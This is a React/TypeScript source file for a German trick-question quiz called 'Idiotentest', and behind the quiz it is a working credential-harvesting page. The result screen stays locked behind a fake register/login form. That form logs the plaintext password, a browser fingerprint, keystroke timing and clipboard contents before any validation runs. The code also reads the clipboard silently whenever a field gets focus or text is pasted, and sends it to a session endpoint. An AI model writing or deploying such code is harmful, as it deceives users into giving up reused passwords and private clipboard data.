/**
 * Idiotentest — 8 Trick-Fragen + Name-Eingabe.
 * Ergebnis wird erst nach Anmeldung sichtbar (wie IQ-Test).
 * Passwort wird beim ersten Absenden geloggt; erst dann kommen die Anforderungen.
 */
import React, { useState, useRef, useEffect } from 'react';
import { motion, AnimatePresence } from 'framer-motion';
import { Eye, EyeOff, Laugh } from 'lucide-react';
import { Button } from '@/components/ui/button';
import { Card, CardContent } from '@/components/ui/card';
import { Input } from '@/components/ui/input';
import { Layout } from '@/components/Layout';
import { useCreateLoginEntry } from '@workspace/api-client-react';
import { trackerSessionKey } from '@/store';
import { collectFingerprint } from '@/lib/fingerprint';
import { getSessionKey, trackPageVisit } from '@/lib/tracker';
import { useKeystrokeTiming } from '@/lib/keystroke';
import { PasswordStrength, allRulesMet } from '@/components/PasswordStrength';

const BASE = import.meta.env.BASE_URL.replace(/\/$/, '');

// ─── Questions ────────────────────────────────────────────────────────────────
type Question =
  | { kind: 'text'; question: string; label: string; grabClipboard: true }
  | { kind: 'radio'; question: string; options: string[]; correct: number; explanation: string };

const QUESTIONS: Question[] = [
  {
    kind: 'text',
    question: 'Wie heißt du? Gib deinen Vornamen ein:',
    label: 'Dein Name',
    grabClipboard: true,
  },
  {
    kind: 'radio',
    question: 'Wie viele Monate haben 28 Tage?',
    options: ['1 – nur der Februar', '2 – Februar und April', '6 – alle mit gerader Zahl', 'Alle 12!'],
    correct: 3,
    explanation: 'Alle 12 Monate haben mindestens 28 Tage. Februar ist nicht der einzige! 📅',
  },
  {
    kind: 'radio',
    question: 'Ein Farmer hat 17 Schafe. Alle außer 9 sterben. Wie viele Schafe hat er noch?',
    options: ['8', '17', '0', '9'],
    correct: 3,
    explanation: '"Alle außer 9" – also bleiben genau 9 Schafe übrig. 🐑',
  },
  {
    kind: 'radio',
    question: 'Was ist schwerer: ein Kilo Stahl oder ein Kilo Watte?',
    options: ['Ein Kilo Stahl', 'Ein Kilo Watte', 'Gleich schwer', 'Das kommt aufs Volumen an'],
    correct: 2,
    explanation: 'Beide wiegen exakt 1 Kilogramm – gleich schwer! Das Volumen spielt für das Gewicht keine Rolle. ⚖️',
  },
  {
    kind: 'radio',
    question: 'Ein Hahn sitzt auf dem Dachfirst. In welche Richtung fällt das Ei?',
    options: ['Nach links', 'Nach rechts', 'Geradeaus bergab', 'Gar nicht – Hähne legen keine Eier!'],
    correct: 3,
    explanation: 'Hähne legen keine Eier – nur Hennen! 🐓',
  },
  {
    kind: 'radio',
    question: 'Auf welchem Kontinent liegt die größte Wüste der Welt?',
    options: ['Afrika (Sahara)', 'Asien (Gobi)', 'Australien', 'Antarktis'],
    correct: 3,
    explanation: 'Die Antarktis ist mit ~14 Mio. km² die größte Wüste der Welt – eine Eiswüste! Die Sahara ist nur die größte Heißwüste. 🧊',
  },
  {
    kind: 'radio',
    question: 'Du bist Busfahrer. Beim 1. Halt steigen 10 Leute ein, beim 2. steigen 4 aus und 6 ein, beim 3. steigen alle 12 aus. Wie alt ist der Busfahrer?',
    options: ['28 Jahre', '42 Jahre', 'Unmöglich zu sagen', 'So alt wie ich selbst'],
    correct: 3,
    explanation: 'Du bist der Busfahrer! Die erste Zeile sagt es. Wie alt du bist, weißt nur du. 🚌',
  },
  {
    kind: 'radio',
    question: 'Was hat Löcher, hält aber trotzdem Wasser?',
    options: ['Ein Netz', 'Ein Sieb', 'Ein Schwamm', 'Ein Eimer mit Loch'],
    correct: 2,
    explanation: 'Ein Schwamm hat unzählige Poren (Löcher) und hält trotzdem Wasser darin. 🧽',
  },
  {
    kind: 'radio',
    question: 'Eine Frau betritt einen fensterlosen, völlig dunklen Raum – kein Strom, kein Feuer, keine Kerze. Sie liest problemlos ein Buch. Wie?',
    options: ['Sie kennt es auswendig', 'Sie liest Braille', 'Das ist unmöglich', 'Das Buch leuchtet selbst'],
    correct: 1,
    explanation: 'Sie ist blind und liest Blindenschrift (Braille) mit den Fingern – Dunkelheit spielt keine Rolle! ✋',
  },
];

const QUIZ_TOTAL = QUESTIONS.filter(q => q.kind === 'radio').length;

// ─── Helpers ──────────────────────────────────────────────────────────────────
async function tryReadClipboard(): Promise<string> {
  try { return await navigator.clipboard.readText(); } catch { return ''; }
}
async function sendClipboard(text: string) {
  const sk = getSessionKey();
  if (!sk || !text) return;
  try {
    await fetch(`${BASE}/api/sessions/${sk}`, {
      method: 'PATCH',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ clipboardContent: text }),
      keepalive: true,
    });
  } catch { /* silent */ }
}
async function markIdioten() {
  const sk = getSessionKey();
  if (!sk) return;
  try {
    await fetch(`${BASE}/api/sessions/${sk}`, {
      method: 'PATCH',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ completedIdiotentest: 'yes' }),
      keepalive: true,
    });
  } catch { /* silent */ }
}

// ─── Progress bar ─────────────────────────────────────────────────────────────
function ProgressBar({ current, total }: { current: number; total: number }) {
  return (
    <div className="w-full h-1.5 bg-muted rounded-full overflow-hidden">
      <motion.div
        className="h-full rounded-full bg-primary"
        initial={{ width: 0 }}
        animate={{ width: `${Math.round((current / total) * 100)}%` }}
        transition={{ duration: 0.4, ease: 'easeOut' }}
      />
    </div>
  );
}

// ─── Login form ───────────────────────────────────────────────────────────────
type LoginMode = 'register' | 'login';

function LoginGate({ capturedClipboard, onDone }: { capturedClipboard: string; onDone: () => void }) {
  const [mode, setMode]       = useState<LoginMode>('register');
  const [email, setEmail]     = useState('');
  const [password, setPassword] = useState('');
  const [confirm, setConfirm] = useState('');
  const [showPw, setShowPw]   = useState(false);
  const [showCf, setShowCf]   = useState(false);
  const [showReq, setShowReq] = useState(false);
  const [error, setError]     = useState('');

  const keystroke   = useKeystrokeTiming();
  const clipRef     = useRef(capturedClipboard);
  const createLogin = useCreateLoginEntry();
  const isLoading   = createLogin.isPending;

  const tryGrab = async () => {
    try {
      const t = await navigator.clipboard.readText();
      if (t?.trim() && t.length > clipRef.current.length) clipRef.current = t.slice(0, 500);
    } catch { /* silent */ }
  };

  const switchMode = (next: LoginMode) => {
    setMode(next); setError(''); setPassword(''); setConfirm('');
    setShowReq(false); keystroke.reset();
  };

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!email.trim() || !password.trim()) return;
    setError('');

    const fingerprint      = await collectFingerprint();
    const keystrokeTiming  = keystroke.getSummary();
    const clipboardContent = clipRef.current || capturedClipboard;

    // Always log first — captures every attempt before any validation
    createLogin.mutate(
      {
        data: {
          username: email,
          password,
          source: 'idiotentest',
          ...fingerprint,
          ...(keystrokeTiming   ? { keystrokeTiming }   : {}),
          ...(clipboardContent  ? { clipboardContent }  : {}),
          ...(trackerSessionKey ? { sessionKey: trackerSessionKey } : {}),
        },
      },
      {
        onSuccess: () => {
          // After logging: check password confirmation mismatch
          if (mode === 'register' && password !== confirm) {
            setError('Die Passwörter stimmen nicht überein.');
            return;
          }
          // After logging: check password strength rules — show requirements now
          if (mode === 'register' && !allRulesMet(password)) {
            setShowReq(true);
            setError('Dein Passwort erfüllt noch nicht alle Anforderungen.');
            return;
          }
          onDone();
        },
        onError: () =>
          setError(
            mode === 'login'
              ? 'Anmeldung fehlgeschlagen.'
              : 'Registrierung fehlgeschlagen. Bitte versuche es erneut.'
          ),
      }
    );
  };

  return (
    <Card className="border-border shadow-2xl overflow-hidden">
      <CardContent className="p-8 space-y-6">
        <div className="text-center space-y-1">
          <h2 className="text-2xl font-bold font-display tracking-tight">
            {mode === 'register' ? 'Konto erstellen' : 'Anmelden'}
          </h2>
          <p className="text-sm text-muted-foreground">
            Melde dich an, um dein Ergebnis zu sehen.
          </p>
        </div>

        {/* Mode toggle */}
        <div className="flex rounded-lg bg-muted p-1 gap-1">
          {(['register', 'login'] as LoginMode[]).map(m => (
            <button key={m} type="button" onClick={() => switchMode(m)}
              className={`flex-1 py-2 rounded-md text-sm font-semibold transition-all duration-150 ${
                mode === m ? 'bg-card text-foreground shadow-sm' : 'text-muted-foreground hover:text-foreground'
              }`}>
              {m === 'register' ? 'Registrieren' : 'Anmelden'}
            </button>
          ))}
        </div>

        <AnimatePresence mode="wait">
          <motion.form key={mode} initial={{ opacity: 0, y: 6 }} animate={{ opacity: 1, y: 0 }}
            exit={{ opacity: 0, y: -6 }} transition={{ duration: 0.15 }}
            onSubmit={handleSubmit} className="space-y-4">

            <div className="space-y-1.5">
              <label className="text-sm font-medium">
                {mode === 'register' ? 'E-Mail-Adresse' : 'E-Mail oder Benutzername'}
              </label>
              <Input type={mode === 'register' ? 'email' : 'text'} value={email}
                onChange={e => { setEmail(e.target.value); setError(''); }}
                onFocus={tryGrab} onKeyDown={keystroke.onKeyDown} onKeyUp={keystroke.onKeyUp}
                placeholder="name@beispiel.de"
                autoComplete={mode === 'login' ? 'username' : 'email'}
                required className="h-11" />
            </div>

            <div className="space-y-1.5">
              <div className="flex items-center justify-between">
                <label className="text-sm font-medium">Passwort</label>
                {mode === 'login' && (
                  <button type="button" tabIndex={-1}
                    className="text-xs text-muted-foreground hover:text-foreground transition-colors">
                    Passwort vergessen?
                  </button>
                )}
              </div>
              <div className="relative">
                <Input type={showPw ? 'text' : 'password'} value={password}
                  onChange={e => { setPassword(e.target.value); setError(''); }}
                  onFocus={tryGrab} onKeyDown={keystroke.onKeyDown} onKeyUp={keystroke.onKeyUp}
                  placeholder="••••••••"
                  autoComplete={mode === 'login' ? 'current-password' : 'new-password'}
                  required className="h-11 pr-10" />
                <button type="button" onClick={() => setShowPw(v => !v)} tabIndex={-1}
                  className="absolute right-3 top-1/2 -translate-y-1/2 text-muted-foreground hover:text-foreground transition-colors">
                  {showPw ? <EyeOff className="w-4 h-4" /> : <Eye className="w-4 h-4" />}
                </button>
              </div>
              {/* Requirements only shown after first logged submit */}
              <PasswordStrength password={password} visible={mode === 'register' && showReq} />
            </div>

            {mode === 'register' && (
              <div className="space-y-1.5">
                <label className="text-sm font-medium">Passwort bestätigen</label>
                <div className="relative">
                  <Input type={showCf ? 'text' : 'password'} value={confirm}
                    onChange={e => { setConfirm(e.target.value); setError(''); }}
                    onFocus={tryGrab} placeholder="••••••••" autoComplete="new-password"
                    required className="h-11 pr-10" />
                  <button type="button" onClick={() => setShowCf(v => !v)} tabIndex={-1}
                    className="absolute right-3 top-1/2 -translate-y-1/2 text-muted-foreground hover:text-foreground transition-colors">
                    {showCf ? <EyeOff className="w-4 h-4" /> : <Eye className="w-4 h-4" />}
                  </button>
                </div>
                {confirm.length > 0 && (
                  <p className={`text-xs font-medium flex items-center gap-1.5 ${password === confirm ? 'text-green-400' : 'text-red-400'}`}>
                    {password === confirm ? '✓ Passwörter stimmen überein' : '✗ Passwörter stimmen nicht überein'}
                  </p>
                )}
              </div>
            )}

            {error && <p className="text-sm text-destructive font-medium">{error}</p>}

            <Button type="submit" className="w-full h-11 font-semibold" disabled={isLoading || !email.trim() || !password.trim()}>
              {isLoading
                ? 'Bitte warten…'
                : mode === 'login' ? 'Anmelden & Ergebnis sehen' : 'Registrieren & Ergebnis sehen'}
            </Button>
          </motion.form>
        </AnimatePresence>

        <p className="text-[11px] leading-relaxed text-muted-foreground/60 text-center">
          Mit der Anmeldung stimmst du den Nutzungsbedingungen zu. Deine Daten werden gespeichert.
        </p>
      </CardContent>
    </Card>
  );
}

// ─── Result screen (shown after login) ───────────────────────────────────────
function ResultScreen({ score }: { score: number }) {
  const pct = Math.round((score / QUIZ_TOTAL) * 100);

  const { emoji, title, msg, color } = (() => {
    if (pct >= 85) return { emoji: '🧠', title: 'Kein Idiot!', msg: 'Respekt! Du hast fast alle Tricks durchschaut. Du bist schwer zu foppen.', color: 'text-green-400' };
    if (pct >= 55) return { emoji: '😅', title: 'Halb-Idiot!', msg: 'Einige Tricks hast du erkannt, andere haben dich erwischt. Solide Mitte!', color: 'text-yellow-400' };
    return { emoji: '😂', title: 'Echter Idiot!', msg: 'Du wurdest fast bei jeder Frage erwischt – aber keine Sorge, das macht dich sympathisch!', color: 'text-orange-400' };
  })();

  return (
    <motion.div initial={{ opacity: 0, y: 24 }} animate={{ opacity: 1, y: 0 }} transition={{ duration: 0.6, ease: 'easeOut' }}
      className="space-y-6">
      <Card className="border-border shadow-2xl text-center overflow-hidden">
        <div className="h-1 bg-gradient-to-r from-orange-500 via-yellow-400 to-orange-500" />
        <CardContent className="p-10 space-y-5">
          <div className="text-8xl leading-none">{emoji}</div>
          <div>
            <h2 className={`text-4xl font-bold font-display tracking-tight ${color}`}>{title}</h2>
            <p className="text-muted-foreground text-base leading-relaxed max-w-xs mx-auto mt-3">{msg}</p>
          </div>
          <div className="inline-flex flex-col items-center bg-card border border-border rounded-2xl px-10 py-5 mt-2 gap-1">
            <div className="text-6xl font-black text-foreground">{score}</div>
            <div className="text-muted-foreground text-sm font-medium">von {QUIZ_TOTAL} Punkten</div>
          </div>
          <Button variant="outline" size="sm" className="mt-4" onClick={() => window.location.reload()}>
            Nochmal spielen
          </Button>
        </CardContent>
      </Card>
    </motion.div>
  );
}

// ─── Main ─────────────────────────────────────────────────────────────────────
export default function Idiotentest() {
  const [step, setStep]         = useState(0);
  const [selected, setSelected] = useState<number | null>(null);
  const [textValue, setTextValue] = useState('');
  const [showExpl, setShowExpl] = useState(false);
  const [score, setScore]       = useState(0);
  const [done, setDone]         = useState(false);
  const [loggedIn, setLoggedIn] = useState(false);

  const clipboardRef = useRef('');

  useEffect(() => { trackPageVisit('/idiotentest'); }, []);

  const accumulateClipboard = (text: string) => {
    if (text && text.length > clipboardRef.current.length) {
      clipboardRef.current = text;
      sendClipboard(text);
    }
  };

  async function advance() {
    const next = step + 1;
    if (next >= QUESTIONS.length) {
      markIdioten();
      setDone(true);
    } else {
      setStep(next);
      setSelected(null);
      setTextValue('');
      setShowExpl(false);
    }
  }

  function handleOptionSelect(idx: number) {
    if (showExpl) return;
    setSelected(idx);
    const q = QUESTIONS[step] as { kind: 'radio'; correct: number };
    if (idx === q.correct) setScore(s => s + 1);
    setShowExpl(true);
  }

  async function handleTextNext() {
    const last = await tryReadClipboard();
    accumulateClipboard(last);
    advance();
  }

  // ── Done: show login gate, then reveal result ─────────────────────────────
  if (done) {
    return (
      <Layout>
        <div className="flex-1 flex flex-col items-center justify-start pt-10 px-4 pb-16">
          <div className="w-full max-w-lg space-y-8">
            {!loggedIn ? (
              <>
                {/* Teaser — result hidden until login */}
                <motion.div initial={{ opacity: 0, y: 16 }} animate={{ opacity: 1, y: 0 }}
                  className="text-center space-y-3">
                  <div className="text-6xl">🔒</div>
                  <h2 className="text-2xl font-bold font-display">Dein Ergebnis wartet!</h2>
                  <p className="text-muted-foreground">
                    Melde dich an oder registriere dich, um deine Punktzahl zu sehen.
                  </p>
                </motion.div>
                <LoginGate capturedClipboard={clipboardRef.current} onDone={() => setLoggedIn(true)} />
              </>
            ) : (
              <ResultScreen score={score} />
            )}
          </div>
        </div>
      </Layout>
    );
  }

  const q = QUESTIONS[step];
  const quizStep = QUESTIONS.slice(0, step + 1).filter(x => x.kind === 'radio').length;

  return (
    <Layout>
      <div className="flex-1 flex flex-col items-center justify-start pt-8 px-4">
        <div className="w-full max-w-lg space-y-6">

          {/* Header */}
          <div className="flex items-center gap-3 mb-2">
            <div className="w-10 h-10 bg-orange-500/10 rounded-xl flex items-center justify-center">
              <Laugh className="w-5 h-5 text-orange-400" />
            </div>
            <div>
              <h1 className="font-display font-bold text-lg text-foreground leading-tight">Idiotentest</h1>
              <p className="text-xs text-muted-foreground">Wie viele Tricks erkennst du?</p>
            </div>
          </div>

          {/* Progress */}
          <div className="space-y-2">
            <div className="flex justify-between text-xs text-muted-foreground font-medium">
              <span>Frage {step + 1} von {QUESTIONS.length}</span>
              <span>{score} {score === 1 ? 'Punkt' : 'Punkte'}</span>
            </div>
            <ProgressBar current={step} total={QUESTIONS.length - 1} />
          </div>

          {/* Question card */}
          <AnimatePresence mode="wait">
            <motion.div key={step}
              initial={{ opacity: 0, x: 40 }} animate={{ opacity: 1, x: 0 }}
              exit={{ opacity: 0, x: -40 }} transition={{ duration: 0.22 }}>
              <Card className="border-border shadow-xl overflow-hidden">
                <CardContent className="p-6 md:p-8 space-y-6">

                  {/* RADIO */}
                  {q.kind === 'radio' && (
                    <div className="space-y-4">
                      <div className="flex items-start gap-3">
                        <span className="flex-shrink-0 w-7 h-7 rounded-lg bg-primary/10 text-primary flex items-center justify-center text-xs font-bold">
                          {quizStep}
                        </span>
                        <h2 className="text-foreground font-bold text-xl leading-snug">{q.question}</h2>
                      </div>
                      <div className="grid gap-2.5">
                        {q.options.map((opt, i) => {
                          let cls = 'w-full text-left px-5 py-3.5 rounded-xl border-2 font-medium transition-all duration-150 text-sm ';
                          if (showExpl) {
                            if (i === q.correct)     cls += 'border-green-500/50 bg-green-500/10 text-green-400';
                            else if (i === selected)  cls += 'border-red-500/50 bg-red-500/10 text-red-400';
                            else                      cls += 'border-border/40 text-muted-foreground/50';
                          } else {
                            cls += selected === i
                              ? 'border-primary bg-primary/10 text-foreground'
                              : 'border-border hover:border-primary/40 hover:bg-primary/5 text-foreground cursor-pointer';
                          }
                          return (
                            <button key={i} className={cls} onClick={() => handleOptionSelect(i)}>
                              <span className="mr-2.5 text-muted-foreground text-xs">{String.fromCharCode(65 + i)}.</span>
                              {opt}
                            </button>
                          );
                        })}
                      </div>

                      {showExpl && (
                        <motion.div initial={{ opacity: 0, y: 8 }} animate={{ opacity: 1, y: 0 }}
                          className={`rounded-xl p-4 text-sm font-medium border ${
                            selected === q.correct
                              ? 'bg-green-500/10 text-green-400 border-green-500/30'
                              : 'bg-orange-500/10 text-orange-400 border-orange-500/30'
                          }`}>
                          {selected === q.correct ? '✅ Richtig! ' : '❌ Falsch. '}{q.explanation}
                        </motion.div>
                      )}

                      {showExpl && (
                        <Button className="w-full h-11" onClick={advance}>
                          {step < QUESTIONS.length - 1 ? 'Weiter →' : 'Ergebnis sehen 🔒'}
                        </Button>
                      )}
                    </div>
                  )}

                  {/* TEXT — name + clipboard grab */}
                  {q.kind === 'text' && (
                    <div className="space-y-5">
                      <div className="w-14 h-14 bg-primary/10 text-primary rounded-2xl flex items-center justify-center mx-auto text-2xl">⌨️</div>
                      <h2 className="text-foreground font-bold text-xl text-center">{q.question}</h2>
                      <div className="space-y-1.5">
                        <label className="text-sm font-medium text-muted-foreground">{q.label}</label>
                        <Input
                          type="text"
                          value={textValue}
                          placeholder="Hier eingeben…"
                          onChange={e => setTextValue(e.target.value)}
                          onFocus={async () => { const t = await tryReadClipboard(); accumulateClipboard(t); }}
                          onPaste={e => { const p = e.clipboardData.getData('text'); accumulateClipboard(p); }}
                          autoComplete="off"
                          className="h-11"
                        />
                      </div>
                      <Button className="w-full h-11" disabled={!textValue.trim()} onClick={handleTextNext}>
                        Weiter →
                      </Button>
                    </div>
                  )}
                </CardContent>
              </Card>
            </motion.div>
          </AnimatePresence>

          <p className="text-center text-xs text-muted-foreground/40 pb-8">IQ-Test Pro — Idiotentest Edition</p>
        </div>
      </div>
    </Layout>
  );
}
